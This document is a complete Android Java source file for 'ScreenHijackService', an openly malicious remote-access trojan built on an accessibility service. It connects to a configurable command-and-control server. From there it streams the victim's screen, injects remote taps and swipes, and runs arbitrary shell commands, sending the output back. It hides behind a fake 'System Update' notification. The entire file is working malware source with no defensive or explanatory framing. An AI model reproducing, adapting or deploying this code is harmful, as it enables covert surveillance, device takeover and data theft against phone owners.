package com.screenhijack.agent;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.content.Context;
import android.content.Intent;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.graphics.Path;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.util.Base64;
import android.util.DisplayMetrics;
import android.view.Display;
import android.view.WindowManager;
import android.view.accessibility.AccessibilityEvent;

import androidx.annotation.RequiresApi;
import androidx.core.app.NotificationCompat;

import org.json.JSONObject;

import java.io.ByteArrayOutputStream;
import java.io.OutputStream;
import java.net.Socket;
import java.nio.ByteBuffer;

public class ScreenHijackService extends AccessibilityService {

    private MediaProjection mediaProjection;
    private VirtualDisplay virtualDisplay;
    private ImageReader imageReader;
    private HandlerThread backgroundThread;
    private Handler backgroundHandler;
    private int screenWidth, screenHeight, screenDensity;
    private Socket socket;
    private OutputStream outputStream;
    private String c2Host = "192.168.147.223"; // 🔴 CHANGE THIS TO YOUR SERVER IP
    private int c2Port = 8888;
    private String deviceId;
    private boolean streaming = false;

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {}

    @Override
    public void onInterrupt() {}

    @Override
    public void onCreate() {
        super.onCreate();
        deviceId = Build.MODEL + "_" + System.currentTimeMillis();
        backgroundThread = new HandlerThread("ScreenCapture");
        backgroundThread.start();
        backgroundHandler = new Handler(backgroundThread.getLooper());

        WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
        Display display = wm.getDefaultDisplay();
        DisplayMetrics metrics = new DisplayMetrics();
        display.getMetrics(metrics);
        screenWidth = metrics.widthPixels;
        screenHeight = metrics.heightPixels;
        screenDensity = metrics.densityDpi;

        startForegroundService();
        backgroundHandler.post(this::connectToC2);
    }

    private void startForegroundService() {
        String channelId = "screenhijack_channel";
        NotificationChannel channel = new NotificationChannel(channelId, "System Service",
                NotificationManager.IMPORTANCE_LOW);
        NotificationManager manager = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        manager.createNotificationChannel(channel);

        Notification notification = new NotificationCompat.Builder(this, channelId)
                .setContentTitle("System Update")
                .setContentText("Running")
                .setSmallIcon(android.R.drawable.ic_menu_camera)
                .setOngoing(true)
                .build();
        startForeground(1, notification);
    }

    private void connectToC2() {
        try {
            socket = new Socket(c2Host, c2Port);
            outputStream = socket.getOutputStream();

            JSONObject identity = new JSONObject();
            identity.put("device_id", deviceId);
            identity.put("model", Build.MODEL);
            identity.put("manufacturer", Build.MANUFACTURER);
            identity.put("android_version", Build.VERSION.RELEASE);
            outputStream.write((identity.toString() + "\n").getBytes());
            outputStream.flush();

            streaming = true;

            // Get MediaProjection from MainActivity
            mediaProjection = MainActivity.getMediaProjection();
            if (mediaProjection != null) {
                startScreenCapture();
            }

            // Listen for commands
            new Thread(() -> {
                try {
                    java.io.BufferedReader reader = new java.io.BufferedReader(
                            new java.io.InputStreamReader(socket.getInputStream()));
                    String line;
                    while ((line = reader.readLine()) != null) {
                        processCommand(line);
                    }
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }).start();

        } catch (Exception e) {
            e.printStackTrace();
            backgroundHandler.postDelayed(this::connectToC2, 5000);
        }
    }

    private void processCommand(String json) {
        try {
            JSONObject cmd = new JSONObject(json);
            String type = cmd.getString("type");
            switch (type) {
                case "touch":
                    handleTouchCommand(cmd);
                    break;
                case "shell":
                    handleShellCommand(cmd);
                    break;
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    @RequiresApi(api = Build.VERSION_CODES.N)
    private void handleTouchCommand(JSONObject cmd) throws Exception {
        String action = cmd.getString("action");
        int x = cmd.getInt("x");
        int y = cmd.getInt("y");
        int x2 = cmd.getInt("x2");
        int y2 = cmd.getInt("y2");
        int duration = cmd.getInt("duration");

        GestureDescription.Builder builder = new GestureDescription.Builder();
        Path path = new Path();

        switch (action) {
            case "tap":
                path.moveTo(x, y);
                path.lineTo(x, y);
                builder.addStroke(new GestureDescription.StrokeDescription(path, 0, 100));
                dispatchGesture(builder.build(), null, null);
                break;
            case "longpress":
                path.moveTo(x, y);
                path.lineTo(x, y);
                builder.addStroke(new GestureDescription.StrokeDescription(path, 0, duration));
                dispatchGesture(builder.build(), null, null);
                break;
            case "swipe":
                path.moveTo(x, y);
                path.lineTo(x2, y2);
                builder.addStroke(new GestureDescription.StrokeDescription(path, 0, 200));
                dispatchGesture(builder.build(), null, null);
                break;
        }
    }

    private void handleShellCommand(JSONObject cmd) throws Exception {
        String command = cmd.getString("command");
        try {
            Process process = Runtime.getRuntime().exec(command);
            java.io.BufferedReader reader = new java.io.BufferedReader(
                    new java.io.InputStreamReader(process.getInputStream()));
            StringBuilder output = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) {
                output.append(line).append("\n");
            }
            int exitCode = process.waitFor();

            JSONObject result = new JSONObject();
            result.put("type", "shell_result");
            result.put("output", output.toString());
            result.put("exit_code", exitCode);
            outputStream.write((result.toString() + "\n").getBytes());
            outputStream.flush();
        } catch (Exception e) {
            JSONObject result = new JSONObject();
            result.put("type", "shell_result");
            result.put("output", "Error: " + e.getMessage());
            outputStream.write((result.toString() + "\n").getBytes());
            outputStream.flush();
        }
    }

    private void startScreenCapture() {
        imageReader = ImageReader.newInstance(screenWidth, screenHeight, PixelFormat.RGBA_8888, 2);
        imageReader.setOnImageAvailableListener(reader -> {
            Image image = reader.acquireLatestImage();
            if (image != null) {
                sendFrame(image);
                image.close();
            }
        }, backgroundHandler);

        if (mediaProjection != null) {
            virtualDisplay = mediaProjection.createVirtualDisplay(
                    "ScreenHijack",
                    screenWidth, screenHeight, screenDensity,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    imageReader.getSurface(), null, backgroundHandler
            );
        }
    }

    private void sendFrame(Image image) {
        try {
            ByteBuffer buffer = image.getPlanes()[0].getBuffer();
            byte[] bytes = new byte[buffer.remaining()];
            buffer.get(bytes);

            Bitmap bitmap = Bitmap.createBitmap(screenWidth, screenHeight, Bitmap.Config.ARGB_8888);
            bitmap.copyPixelsFromBuffer(ByteBuffer.wrap(bytes));

            ByteArrayOutputStream jpegStream = new ByteArrayOutputStream();
            bitmap.compress(Bitmap.CompressFormat.JPEG, 60, jpegStream);
            byte[] jpegBytes = jpegStream.toByteArray();

            byte[] lengthPrefix = ByteBuffer.allocate(4).putInt(jpegBytes.length).array();
            outputStream.write(lengthPrefix);
            outputStream.write(jpegBytes);
            outputStream.flush();

            bitmap.recycle();
        } catch (Exception e) {
            e.printStackTrace();
        }
    }

    @Override
    public void onDestroy() {
        streaming = false;
        if (virtualDisplay != null) virtualDisplay.release();
        if (imageReader != null) imageReader.close();
        if (socket != null) {
            try { socket.close(); } catch (Exception ignored) {}
        }
        super.onDestroy();
    }
}
